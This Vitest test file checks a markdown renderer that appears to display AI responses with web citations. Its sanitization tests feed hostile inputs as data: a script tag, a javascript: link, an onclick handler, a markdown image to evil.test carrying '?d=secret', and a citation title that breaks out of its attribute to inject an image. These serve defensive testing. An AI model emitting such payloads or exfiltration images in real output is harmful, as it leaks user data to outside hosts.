import { describe, expect, it } from "vitest";
import { renderMarkdown } from "../src/panel/markdown";

describe("markdown rendering", () => {
  it("renders formatting and highlighted code", () => {
    const html = renderMarkdown("# Hi\n\n**bold** and `x`\n\n```js\nconst a = 1;\n```");
    expect(html).toContain("<h1>Hi</h1>");
    expect(html).toContain("<strong>bold</strong>");
    expect(html).toContain("hljs-keyword");
    expect(html).toContain("data-copy");
  });
  it("sanitizes scripts, event handlers and images (no exfiltration via markdown images)", () => {
    const html = renderMarkdown('<script>alert(1)</script><a href="javascript:alert(1)" onclick="x()">x</a> ![t](https://evil.test/p.png?d=secret)');
    expect(html).not.toContain("<script");
    expect(html).not.toContain("onclick");
    expect(html).not.toContain("javascript:");
    expect(html).not.toContain("<img");
  });
  it("opens links in a new tab without opener", () => {
    expect(renderMarkdown("[a](https://x.test)")).toContain('rel="noopener noreferrer"');
  });
  it("keeps the inline link supplied by Responses and treats its title as text", () => {
    const text = "**사양** ([제조사](https://vendor.test/product))";
    const title = '사양"><img src="https://bad.test/">';
    const holder = document.createElement("div");
    holder.innerHTML = renderMarkdown(text, [{ title, url: "https://vendor.test/product", end: text.length }]);
    expect(holder.querySelectorAll("a")).toHaveLength(1);
    expect(holder.querySelector<HTMLAnchorElement>("a.web-citation")?.title).toBe(title);
    expect(holder.querySelector("img")).toBeNull();
    expect(holder.querySelector("strong")?.textContent).toBe("사양");
  });
  it("keeps the text for missing offsets and drops non-web and credential-bearing sources", () => {
    const holder = document.createElement("div");
    holder.innerHTML = renderMarkdown("정답입니다.", [
      { url: "https://valid.test/path(1)", title: "문서", end: 999 },
      { url: "https://private:password@invalid.test/", title: "계정" },
      { url: "file:///tmp/local", title: "파일" },
    ]);
    expect(holder.textContent).toContain("정답입니다. valid.test");
    expect(holder.querySelectorAll("a")).toHaveLength(1);
    expect(holder.querySelector("a")?.href).toBe("https://valid.test/path(1)");
  });
});
